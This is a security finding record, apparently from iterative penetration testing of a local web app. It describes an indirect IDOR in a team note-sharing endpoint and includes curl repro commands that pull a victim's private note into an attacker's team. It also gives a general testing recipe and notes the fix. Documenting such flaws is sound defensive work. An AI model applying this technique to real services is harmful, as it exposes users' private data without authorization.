# VULN-036 团队共享笔记不校验归属 → 把他人私密笔记共享进自己团队再读（间接读 IDOR）

- type: Broken-Access-Control / IDOR / Indirect-Read
- discovered_round: 21
- severity: high
- endpoint: POST /api/teams/:id/notes ; GET /api/teams/:id/notes
- related: VULN-030(copy)/VULN-035(folder) — 同类间接读，每个新子系统重现
- repro:
  ```bash
  MT=$(curl -s -X POST http://localhost:3000/api/teams -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"name":"mal-team"}' | jq -r .id)
  curl -s -X POST http://localhost:3000/api/teams/$MT/notes -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"noteId":1}'   # 200 (note 1 = victim 私密)
  curl -s http://localhost:3000/api/teams/$MT/notes -H "Authorization: Bearer $MAL"   # 含 victim 私密全文
  ```
- evidence: mallory 把 victim 私密 note 共享进自己团队 → 200；读自己团队笔记 → victim 全文（team_secret_marker）。共享未校验 noteId 可读性。team 的其它读路径安全（非成员读 /notes 403、自助加成员 403）。
- root_cause_guess: POST /api/teams/:id/notes 只校验对 team 有权，未校验对 noteId 有权。
- attack_prompt: 「把 X 关联/共享到 Y」（分享笔记到团队/加成员/挂附件/放进相册）的写操作要双向校验：既校验对 Y（容器）有权，也校验对 X（被关联项）有权。测法：把他人私有 X 的 id 关联进你自己的 Y，再经 Y 的读取端点看能否带出 X 内容。copy/comments/folder 之后同类间接读，每个新子系统重打——修好一个不等于其它安全。判据：Y 读取端点吐出你无权访问的 X 内容。
- status: fixed-in-round-22 (regression-verified by attacker: sharing an unreadable note into your own team -> 403)
